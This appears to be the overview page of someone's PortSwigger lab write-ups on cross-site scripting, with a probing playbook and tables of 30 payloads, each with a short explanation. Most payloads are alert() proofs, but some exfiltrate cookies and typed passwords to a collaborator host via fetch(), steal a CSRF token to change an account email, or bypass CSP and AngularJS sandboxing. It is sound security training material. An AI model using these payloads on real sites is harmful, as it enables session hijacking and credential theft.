# Cross-Site Scripting (XSS)

**Status: Complete — 30/30 PortSwigger labs**

XSS write-ups are grouped by sink/context family rather than one file per lab, since many labs share a mechanism and the interesting part is the *pattern*, not each individual payload. Five sub-pages:

- [Reflected & Stored basics](./01-reflected-and-stored-basics.md)
- [DOM-based XSS](./02-dom-based-xss.md)
- [XSS contexts (filter/encoding bypasses)](./03-xss-contexts.md)
- [Exploiting XSS (full attack chains)](./04-exploiting-xss.md)
- [Expert-level labs (CSP bypasses, sandbox escapes)](./05-expert-labs.md)

## The core mental model

Every XSS lab is answering the same two questions:

1. **Where does attacker-controlled data land?** (the *sink* — HTML body, an attribute, a `<script>` string, a JS template literal, a JSON blob inside a script, a framework expression like AngularJS `{{ }}`)
2. **What, if anything, strips or encodes dangerous characters before it gets there?** (the *filter* — and critically, filters are almost never "all encoding everywhere"; they target specific characters, and the gap is whatever they miss)

Once you know the sink and the filter's exact blind spot, the payload shape mostly writes itself.

## Reusable playbook (apply to any new reflection you find)

1. **Confirm it's your input with a trivial canary first** (`xsstest123`) before trying any payload — don't skip straight to constructing an attack.
2. **View raw page source**, not the rendered DOM, to see the *actual* sink: is it HTML body text, inside `value="..."`, inside a `<script>` block, inside a template literal, inside a JSON object?
3. **Character-by-character probe the filter** in Burp Repeater: send `<`, `>`, `'`, `"`, `` ` ``, `\` one at a time and read the raw response — is each one stripped, HTML-entity-encoded, backslash-escaped, or passed through untouched? Never assume full encoding from one failed attempt.
4. **Pick the payload family that matches both the sink and the filter gap** — see the sub-pages for the full decision tree.
5. **If it's reflected (not stored), it must be delivered via the exploit server** — pasting it into an unrelated field (like a comment box) just shows it as inert text if that field isn't the actual sink.
6. **Check whether the trigger needs interaction.** A self-triggered mouse event (`onclick`, `onmouseover`) may not fire for an automated victim/scanner — prefer `onload`, `onerror`, `autofocus`+`onfocus`, or a forced `onresize` for labs that must fire with zero interaction.

See [`notes/xss-sink-reference.md`](../../notes/xss-sink-reference.md) for the full sink-by-sink payload reference table.

## Lab-by-lab: every payload and why it worked

### Reflected & stored basics, DOM-based ([detail](./01-reflected-and-stored-basics.md), [detail](./02-dom-based-xss.md))

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 1 | Reflected XSS into HTML context with nothing encoded | `<script>alert(1)</script>` | No encoding at all on reflection — the tag is parsed and executed as-is. |
| 2 | Stored XSS into HTML context with nothing encoded | `<script>alert('XSS')</script>` | Same as above, but persisted via a blog comment — fires on every later page load, not just the submitting request. |
| 3 | DOM XSS in `document.write` sink, source `location.search` | `'"><svg onload=alert(1)>` | Client-side JS writes the URL's query string straight into the page via `document.write` with no sanitization — a new tag with an auto-firing `onload` executes immediately. |
| 4 | DOM XSS in `innerHTML` sink, source `location.search` | `<img src=x onerror=alert(1)>` | `innerHTML` never executes injected `<script>` tags, but it does render element markup — a deliberately-broken image guarantees `onerror` fires (a bare `<svg onerror=...>` has nothing to "error" on and stays silent). |
| 5 | DOM XSS in jQuery anchor `href` sink, source `location.search` | `javascript:alert(document.cookie)` | The sink builds a link's `href` directly from the query string — a `javascript:` URI runs as code the moment the link is clicked. |
| 6 | DOM XSS in jQuery selector sink via `hashchange` event | `<img src=1 onerror=print()>` delivered via an iframe that changes its own hash after load | jQuery's `$()` parses any string that *looks like* it starts with a tag as HTML, not a CSS selector. This sink only reacts to the hash *changing* post-load, so delivery needs an iframe whose `onload` handler appends to its own `src` — triggering `hashchange` for a simulated victim. |
| 10 | DOM XSS in `document.write` sink inside a `<select>` element | `</option></select><img src=x onerror=alert(1)>` | Anything nested inside `<select>` is rendered as plain dropdown text — closing the select out first, then adding a real tag after it, is what actually executes. |
| 11 | DOM XSS in AngularJS expression, angle brackets/quotes encoded | `{{constructor.constructor('alert(1)')()}}` | AngularJS evaluates `{{ }}` as a live expression inside any `ng-app`-scanned element — no tags needed. The string passed to `constructor.constructor(...)` is the literal *body* of a new function; the trailing `()` executes it. |
| 12 | Stored DOM XSS (non-global `.replace()` filter) | `<><img src=1 onerror=alert(1)>` | The app's `escapeHTML()` used `.replace('<','&lt;').replace('>','&gt;')` with no `g` flag — only the *first* `<`/`>` get escaped. A dummy leading `<>` pair soaks up that one-time replace, letting the real payload through untouched. |
| 13 | Reflected DOM XSS (JSON-in-script sink) | `\"-alert(1)}//` | The search term is reflected inside a JSON-like object literal embedded in a `<script>` block. `\"` escapes the embedded string, `-alert(1)` runs as a live expression, `}` closes the object, `//` comments out the rest. |

### XSS contexts — filter/encoding bypasses ([detail](./03-xss-contexts.md))

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 7 | Reflected XSS into attribute, angle brackets HTML-encoded | `" onmouseover="alert(1)` | Tags are blocked by the encoding, but input lands inside an existing attribute — breaking out with the matching quote and adding a new event-handler attribute needs no angle brackets at all. |
| 8 | Stored XSS into anchor `href` attribute, double quotes HTML-encoded | `javascript:alert(document.cookie)` as the full "Website" field value | The entire `href` comes from one form field with no surrounding fixed text — no escaping or breakout needed, just submit the payload as the whole value. |
| 9 | Reflected XSS into a JavaScript string, angle brackets HTML-encoded | `';alert(document.cookie)//` | Injection lands inside `var x = '...'` in an actual `<script>` block — closing the string, writing a real statement, then commenting out the remainder of the line. |
| 14 | Reflected XSS, most tags/attributes blocked (WAF) | `<iframe src="https://TARGET/?search=%3Cbody%20onresize%3Dprint()%3E" onload="this.style.width='100px'"></iframe>` | Tag-by-tag probing found `<body>` and its `onresize` attribute both pass the WAF. Since nothing resizes on normal load, the exploit-server iframe forces a resize itself via its own `onload` handler. |
| 15 | Reflected XSS, all standard tags blocked except custom ones | `<xss id=x onfocus=alert(document.cookie) tabindex=1>` | Made-up tags aren't on any blocklist but have no native behavior — `tabindex` makes the element focusable, and the page's auto-focus-on-load behavior fires `onfocus` with zero interaction. |
| 16 | Reflected XSS with some SVG markup allowed | `<svg><animatetransform onbegin=alert(1) attributeName=transform>` | Found via Burp Intruder batch-testing SVG sub-tag variants from PortSwigger's cheat sheet — `animate`/`animatemotion`/`set` were all blocked, but `animatetransform` specifically wasn't. |
| 17 | Reflected XSS in canonical `<link>` tag | `?%27accesskey=%27x%27onclick=%27alert(1)` | The home page reflects its own raw, still-percent-encoded query string into `<link rel="canonical" href='...'>`, wrapped in **single** quotes. `accesskey`+`onclick` gives a non-interactive `<link>` tag a trigger — Chrome-only. |
| 18 | Reflected XSS, JS string, quote and backslash both escaped | `</script><script>alert(1)</script>` | Neither breakout nor escape-cancelling works against this filter, but angle brackets pass untouched — the HTML parser looks for a literal `</script>` as plain text before the JS parser ever runs. |
| 19 | Reflected XSS, JS string, quote escaped but backslash untouched | `\'-alert(1)//` | The filter escapes only the quote it finds — an attacker-supplied leading backslash combines with the filter's inserted one into a complete `\\` sequence, leaving the real quote right after it unescaped. |
| 20 | Stored XSS into `onclick` event handler, quotes/backslash escaped | `http://foo?&apos;-alert(1)-&apos;` as the "Website" field | The filter only ever escapes literal `'` bytes — the HTML entity `&apos;` passes through untouched and is only decoded back into a real quote by the browser *after* server-side escaping has already run. |
| 21 | Reflected XSS into a template literal, everything Unicode-escaped | `${alert(1)}` | Template literals support `${...}` substitution that evaluates as live code without ever breaking out of or closing the surrounding backtick string. |

### Exploiting XSS — full attack chains ([detail](./04-exploiting-xss.md))

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 22 | Exploiting XSS to steal cookies | `<script>fetch('https://COLLABORATOR', {method:'POST', mode:'no-cors', body: document.cookie});</script>` | `mode:'no-cors'` lets the cross-origin POST go through even though the response can't be read — enough to exfiltrate the victim's `document.cookie` to Collaborator, then hijack the session by pasting it into your own browser's cookie store. |
| 23 | Exploiting XSS to capture passwords | `<input name=username id=username> <input type=password name=password onclick="if(this.value.length)fetch('COLLABORATOR',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">` | Injects fake login fields directly into the real login page via a stored comment — exfiltrates real credentials the moment the victim (the admin) types them in, believing it's the genuine form. |
| 24 | Exploiting XSS to bypass CSRF defenses | Two-step `XMLHttpRequest`: GET `/my-account`, regex out the live `csrf` token, then POST it with a new email to `/my-account/change-email` | The injected script runs *as* the victim in their own origin, so both requests carry their session cookies automatically — defeating the CSRF token without ever needing to see or guess it in advance. |

### Expert-level labs ([detail](./05-expert-labs.md))

| # | Lab | Payload | Why it worked |
|---|---|---|---|
| 25 | Reflected XSS with AngularJS sandbox escape, no strings allowed | `toString().constructor.prototype.charAt%3d[].join;[1]\|orderBy:toString().constructor.fromCharCode(...)` | `toString()` manufactures a real string with zero quotes typed; overwriting `String.prototype.charAt` silently breaks AngularJS's internal "is this safe" check (which calls `.charAt()` internally), for every string on the page from then on. |
| 26 | Reflected XSS with AngularJS sandbox escape and CSP | `<input id=x ng-focus=$event.composedPath()\|orderBy:'(z=alert)(document.cookie)'>` with URL fragment `#x` | A URL fragment matching the input's `id` auto-focuses it with zero interaction; the fired `ng-focus` runs pure AngularJS expression syntax (assignment+invocation) inside the already-loaded, CSP-permitted interpreter — never touching `eval`/`Function()`, so CSP never sees anything to block. |
| 27 | Reflected XSS with event handlers and `href` both blocked | `<svg><a><animate attributeName="href" values="javascript:alert(1)" /><text x="20" y="20">Click me</text></a></svg>` | SVG's `<animate>` sets a target attribute dynamically *at runtime*, not as a static attribute in the submitted markup — a filter inspecting only the literal submitted HTML never sees `href=` appear at all. |
| 28 | Reflected XSS in a JavaScript URL, some characters blocked | `test='-alert\`1337\`-'` as an extra query parameter | `(` `)` `&` `%` were stripped outright, but `'`/`` ` `` were merely percent-encoded — since the sink is a `javascript:` URI, the entire string is percent-*decoded* right before execution, undoing that "encoding" after the filter already ran. A tagged-template-literal call works around the stripped parentheses. |
| 29 | Reflected XSS, very strict CSP, dangling markup attack | `blah@blah"><button formaction="https://EXPLOIT-SERVER" formmethod="get">Click me</button>` in the `email` field | The CSP header was missing `form-action` entirely — injecting an extra submit button onto the *real* form (which already carries a valid CSRF token) hijacks the submission without creating any new script-execution context for CSP to block. |
| 30 | Reflected XSS protected by CSP, with CSP bypass | `?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'` | The CSP header's own `report-uri` directive reflected the `token` parameter unescaped — injecting a `;` terminates it early and appends a fresh `script-src-elem 'unsafe-inline'` directive, which is *more specific* than (and overrides) the existing `script-src 'self'` for `<script>` elements specifically. |
